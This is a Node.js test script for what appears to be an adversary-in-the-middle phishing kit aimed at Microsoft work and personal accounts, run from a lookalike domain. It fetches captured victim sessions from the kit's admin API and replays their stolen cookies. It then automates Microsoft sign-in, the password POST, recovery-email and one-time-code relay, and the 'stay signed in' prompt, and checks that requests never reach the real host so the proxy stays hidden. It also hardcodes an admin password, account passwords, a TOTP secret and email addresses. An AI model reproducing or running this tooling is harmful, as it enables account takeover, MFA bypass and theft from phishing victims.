'use strict';

// Replay smoke. Opens a captured session through the live injector in a real
// headless Chrome and walks it to the app, printing PASS/FAIL per step and the
// upstream answer for the password POST. This is the missing half of
// flow-smoke.cjs (that one walks a *visitor*; this one walks a *replay*).
//
//   node scripts/replay-smoke.cjs --account personal
//   node scripts/replay-smoke.cjs --account personal --code 123456
//   node scripts/replay-smoke.cjs --account work --sid <session id>
//
// Uses the newest READY session of that phishlet unless --sid is given. The
// password POST's status and body are reported verbatim: a consumer replay that
// dies on `contextID ... did not have a matching cookie` is a FAIL with the
// error text, not a hang.

const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawn } = require('child_process');

const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const BASE = (process.env.FLOW_BASE || 'https://cloudacmportal.com').replace(/\/$/, '');
const BASE_HOST = new URL(BASE).hostname;
const ADMIN_BASE = (process.env.FLOW_ADMIN || BASE.replace('://', '://admin.')).replace(/\/$/, '');
const ADMIN_USER = process.env.SABLE_ADMIN_USER || 'admin';
const ADMIN_PASS = process.env.SABLE_ADMIN_PASS || 'Mathebulalungile!1';
const UA = process.env.FLOW_UA || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:165.0) Gecko/20100101 Firefox/165.0';
const LOG = path.join(__dirname, '..', 'replay-smoke.log');
const SHOT = path.join(__dirname, '..', 'replay-smoke-fail.png');
const ID_SEL = '#i0116,input[name=loginfmt],input[type=email],input[autocomplete=username],input[name=username]';
const PASS_SEL = 'input[name=passwd],#i0118,input[type=password]';
const CODE_SEL = 'input[name=otc],#idTxtBx_SAOTCC_OTC,input[autocomplete=one-time-code]';

const args = process.argv.slice(2);
const arg = (n, d) => { const i = args.indexOf('--' + n); return i > -1 ? args[i + 1] : d; };
const ACCOUNT = arg('account', 'personal');
const SID = arg('sid', '');
const CODE = arg('code', process.env.FLOW_CODE || '');

const ACCOUNTS = {
  work: {
    phishlet: 'microsoft',
    upn: process.env.FLOW_UPN || 'probe@WearittodayLLC.onmicrosoft.com',
    pass: process.env.FLOW_PASS || 'Mathebulalungile!1',
    totp: process.env.FLOW_TOTP || '7TGFWKLZ5MHSRFVL'
  },
  personal: {
    phishlet: 'microsoft-personal',
    upn: process.env.FLOW_UPN || 'jadedtools@outlook.com',
    pass: process.env.FLOW_PASS || 'Mathebulalungile',
    totp: ''
  }
};
const A = ACCOUNTS[ACCOUNT];
if (!A) { console.error('--account must be work|personal'); process.exit(2); }

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const log = (s) => { const line = `${new Date().toISOString()} ${s}`; console.log(s); try { fs.appendFileSync(LOG, line + '\n'); } catch (e) {} };
const fails = [];
function pass(step) { log(`PASS ${step}`); }
function fail(step, detail) {
  log(`FAIL ${step}${detail ? ' — ' + detail : ''}`);
  fails.push(step + (detail ? ': ' + detail : ''));
}

const auth = 'Basic ' + Buffer.from(`${ADMIN_USER}:${ADMIN_PASS}`).toString('base64');
async function api(p, opt = {}) {
  const r = await fetch(ADMIN_BASE + p, { ...opt, headers: { authorization: auth, ...(opt.headers || {}) } });
  const text = await r.text();
  let body; try { body = JSON.parse(text); } catch (e) { body = text; }
  if (!r.ok) throw new Error(`${p} -> ${r.status} ${String(text).slice(0, 160)}`);
  return body;
}

// ---- browser ---------------------------------------------------------------
let ws, chrome, send, ev, docs, offhost, ppsecure;
const FreePort = {
  async pick() {
    for (let p = 9800; p < 9880; p++) {
      try { await fetch(`http://127.0.0.1:${p}/json/version`, { signal: AbortSignal.timeout(250) }); }
      catch (e) { return p; }
    }
    return 9800 + Math.floor(Math.random() * 80);
  }
};

async function launch() {
  const prof = path.join(os.tmpdir(), 'replay-' + Date.now());
  const port = await FreePort.pick();
  chrome = spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-sandbox', '--no-first-run', `--user-agent=${UA}`,
    `--user-data-dir=${prof}`, `--remote-debugging-port=${port}`, 'about:blank'], { stdio: 'ignore' });
  let target = null;
  for (let i = 0; i < 100 && !target; i++) {
    await sleep(250);
    try { target = (await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()).find((x) => x.type === 'page'); } catch (e) {}
  }
  if (!target) throw new Error('chrome did not expose a target');
  ws = new WebSocket(target.webSocketDebuggerUrl);
  await new Promise((r) => { ws.onopen = r; });
  let id = 0; const pend = new Map();
  send = (m, p = {}) => new Promise((res) => { const my = ++id; pend.set(my, res); ws.send(JSON.stringify({ id: my, method: m, params: p })); });
  ws.onmessage = (x) => {
    const m = JSON.parse(x.data);
    if (m.id && pend.has(m.id)) { pend.get(m.id)(m.result); pend.delete(m.id); return; }
    if (m.method === 'Network.requestWillBeSent' && m.params.type === 'Document') {
      let h = ''; try { h = new URL(m.params.request.url).hostname; } catch (e) {}
      docs.push(m.params.request.url);
      if (h && !h.endsWith(BASE_HOST)) offhost.add(h);
    }
    if (m.method === 'Network.responseReceived' && /ppsecure|post\.srf/i.test(m.params.response.url)) {
      ppsecure = { url: m.params.response.url, status: m.params.response.status, requestId: m.params.requestId };
      send('Network.getResponseBody', { requestId: m.params.requestId }).then((r) => {
        if (r && r.body) ppsecure.body = r.body.slice(0, 600);
      }, () => {});
    }
  };
  ev = async (e) => { const r = await send('Runtime.evaluate', { expression: e, returnByValue: true, awaitPromise: true }); return r && r.result ? r.result.value : undefined; };
  await send('Runtime.enable'); await send('Network.enable'); await send('Page.enable');
  docs = []; offhost = new Set(); ppsecure = null;
}
const bodyText = async () => String((await ev('document.body?document.body.innerText:""')) || '');
const vis = (s) => ev(`(function(){var e=document.querySelector(${JSON.stringify(s)});return !!(e&&e.getClientRects().length)})()`);
const type = (s, v) => ev(`(function(){var l=[...document.querySelectorAll(${JSON.stringify(s)})];var e=l.find(x=>x.getClientRects().length)||l[0];if(!e)return false;e.focus();var st=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set;st.call(e,${JSON.stringify(v)});e.dispatchEvent(new Event('input',{bubbles:true}));e.dispatchEvent(new Event('change',{bubbles:true}));return true})()`);
async function typeText(sel, text) {
  const ok = await ev(`(function(){var l=[...document.querySelectorAll(${JSON.stringify(sel)})].filter(x=>x.getClientRects().length);var e=l[0];if(!e)return false;e.focus();return true})()`);
  if (!ok) return false;
  await send('Input.insertText', { text });
  await sleep(150);
  const got = await ev('document.activeElement&&document.activeElement.value');
  if (got !== text) { await type(sel, text); await sleep(150); }
  return String(await ev('document.activeElement&&document.activeElement.value')) === text;
}
const clickText = (src) => ev(`(function(){var r=${src};var all=[...document.querySelectorAll('button,a,[role=button],input[type=submit],div,span')].filter(function(y){var t=(y.innerText||y.value||'').trim();return r.test(t)&&y.getClientRects().length&&t.length<70});if(!all.length)return false;var b=all[all.length-1];b.scrollIntoView({block:'center'});var g=b.getBoundingClientRect();for(const e of ['mousedown','mouseup','click'])b.dispatchEvent(new MouseEvent(e,{bubbles:true,clientX:g.x+g.width/2,clientY:g.y+g.height/2}));return true})()`);
async function submitForm() {
  const ok = await ev(`(function(){var b=document.querySelector('#idSIButton9,input[type=submit],button[type=submit]');if(!b)return false;b.scrollIntoView({block:'center'});b.click();return true})()`);
  if (!ok) return false;
  await sleep(1200);
  return true;
}
async function waitForSoft(fn, ms = 8000) {
  const end = Date.now() + ms;
  while (Date.now() < end) { if (await fn()) return true; await sleep(400); }
  return false;
}
async function shot() { try { const r = await send('Page.captureScreenshot', { format: 'png' }); if (r && r.data) fs.writeFileSync(SHOT, Buffer.from(r.data, 'base64')); } catch (e) {} }

// ---- main ------------------------------------------------------------------
(async () => {
  fs.writeFileSync(LOG, `${new Date().toISOString()} replay-smoke account=${ACCOUNT} base=${BASE}\n`);
  let sid = SID;
  try {
    await api('/api/status.json');
    pass('admin API reachable');
  } catch (e) { fail('admin API reachable', e.message); return finish(); }

  if (!sid) {
    try {
      const sessions = await api('/api/sessions.json');
      const pool = sessions
        .filter((s) => s.phishlet === A.phishlet && !s.noise)
        .sort((a, b) => Number(b.first_seen || 0) - Number(a.first_seen || 0));
      const ready = pool.find((s) => s.ready);
      const pick = ready || pool[0];
      if (!pick) throw new Error('no captured ' + A.phishlet + ' session');
      sid = pick.id;
      pass('session picked ' + String(sid).slice(0, 8) + (ready ? ' (ready)' : ' (NOT ready — stale fallback)'));
    } catch (e) { fail('session picked', e.message); return finish(); }
  } else pass('session ' + String(sid).slice(0, 8) + ' (from --sid)');

  let live;
  try {
    live = await api('/api/live/' + encodeURIComponent(sid), { method: 'POST' });
    pass('live link minted (' + (live.cookieCount || 0) + ' cookies)');
    log('INFO target: ' + String(live.target || '').slice(0, 140));
  } catch (e) { fail('live link minted', e.message); return finish(); }

  try {
    await launch();
    await send('Page.navigate', { url: live.url });
    await sleep(2500);
    const hadCover = await waitForSoft(() => ev(`!!document.querySelector('form[action*="/.sable/cover"]')`), 8000);
    if (hadCover) {
      pass('cover page');
      await ev(`(function(){var f=document.querySelector('form[action*="/.sable/cover"]');if(f)f.requestSubmit()})()`);
      await sleep(1500);
    }
  } catch (e) { fail('browser boot', e.message); return finish(); }

  // The injector lands on the sign-in landing for a consumer replay (identifier
  // prefilled on the work one is not: type it when the field is there).
  if (await waitForSoft(() => vis(ID_SEL), 15000)) {
    const pre = String(await ev(`(document.querySelector(${JSON.stringify(ID_SEL)})||{}).value||''`));
    if (!pre) { await typeText(ID_SEL, A.upn); await sleep(300); await submitForm(); }
    else { pass('identifier prefilled'); await submitForm(); }
    await sleep(1500);
  }

  // MSA may demand a proof before the password ("Verify your email"): take
  // "Use your password" so the run still exercises the password POST.
  if (await waitForSoft(async () => /verify your email|use your password/i.test(await bodyText()), 20000)) {
    if (await clickText('/^use your password$/i')) { pass('proof pane: took use-your-password'); await sleep(1800); }
  }

  const gotPassword = await waitForSoft(() => vis(PASS_SEL), 25000);
  if (!gotPassword) {
    const pane = (await bodyText()).replace(/\s+/g, ' ').slice(0, 220);
    if (/pick an account|choose an account/i.test(pane)) fail('password page', 'account picker: ' + pane);
    else if (await vis(CODE_SEL)) pass('code page (no password step)');
    else fail('password page', 'title=' + await ev('document.title') + ' | ' + pane);
  } else {
    pass('password page');
    await typeText(PASS_SEL, A.pass);
    await sleep(400);
    await submitForm();
    await sleep(4000);
    if (!ppsecure) await waitForSoft(async () => !!ppsecure, 6000);
    if (!ppsecure) fail('password POST', 'the page posted nothing to ppsecure');
    else if (ppsecure.status >= 400) fail('password POST', ppsecure.status + ' ' + (ppsecure.body || '').replace(/\s+/g, ' ').slice(0, 300));
    else pass('password POST ' + ppsecure.status);
  }

  // MSA asks for the recovery address before it will send a code; take it, then
  // (with --code) submit what the operator relayed.
  if (/verify your email|send code/i.test(await bodyText())) {
    const f = await typeText('#proof-confirmation-email-input', process.env.FLOW_MAIL || 'stevedutton186@gmail.com');
    if (f) {
      pass('recovery email prefilled');
      await sleep(300);
      if (await clickText('/^send code$/i')) { pass('code requested'); await sleep(2500); }
    }
  }

  // Interactive tail: emailed code (personal) or TOTP (work) if it is demanded.
  if (await waitForSoft(async () => vis(CODE_SEL) || /stay signed in\?/i.test(await bodyText()), 25000)) {
    if (await vis(CODE_SEL)) {
      pass('code field');
      if (CODE) { await type(CODE_SEL, CODE); await sleep(300); await submitForm(); }
      else log('INFO code pane reached — re-run with --code to finish');
    }
  } else log('INFO after the password: ' + (await bodyText()).replace(/\s+/g, ' ').slice(0, 220));

  for (let i = 0; i < 8; i++) {
    if (/stay signed in\?/i.test(await bodyText())) {
      pass('KMSI shown');
      await ev(`(function(){var b=document.querySelector('#idSIButton9');if(b)b.click();else{var x=[...document.querySelectorAll('button')].find(y=>/^yes$/i.test((y.innerText||'').trim()));if(x)x.click()}})()`);
      break;
    }
    await sleep(1000);
  }

  const wantApp = Boolean(CODE) || ACCOUNT === 'work';
  const landed = await waitForSoft(async () => {
    const href = String(await ev('location.href') || '');
    const title = String(await ev('document.title') || '');
    if (/outlookcloud\.[^/]+\/(mail|owa)\//.test(href) && !/sign in to your account/i.test(title)) return true;
    return /inbox|new mail|outlook|good (morning|afternoon|evening)|documents|open in/i.test(await bodyText());
  }, 90000);
  if (landed) pass('flow completes');
  else if (wantApp) fail('flow completes', String(await ev('location.href')).slice(0, 140) + ' | ' + String(await ev('document.title')));
  else log('INFO flow stops before the app (relay a code with --code)');

  // The proxy must report the session's requests and no 5xx.
  try {
    const logs = await api('/api/logs.json?limit=400');
    const mine = logs.filter((r) => r.session_id === sid);
    const bad = mine.filter((r) => r.status >= 500);
    if (bad.length) fail('no 5xx on the replay', bad.length + ' e.g. ' + bad[0].host + String(bad[0].url).slice(0, 80));
    else pass('no 5xx on the replay');
    const post = mine.filter((r) => /ppsecure/.test(String(r.url))).pop();
    if (post) log('INFO engine log: ppsecure ' + post.status);
  } catch (e) { fail('engine evidence', e.message); }

  if (offhost.size) fail('no real-host leak', [...offhost].slice(0, 4).join(', '));
  else pass('no real-host leak');
  await finish();
})().catch(async (e) => { fail('crash', e.message); await finish(); });

async function finish() {
  if (fails.length) await shot();
  log(`RESULT ${fails.length ? 'FAIL (' + fails.length + ')' : 'PASS'}`);
  if (chrome) try { chrome.kill(); } catch (e) {}
  process.exit(fails.length ? 1 : 0);
}
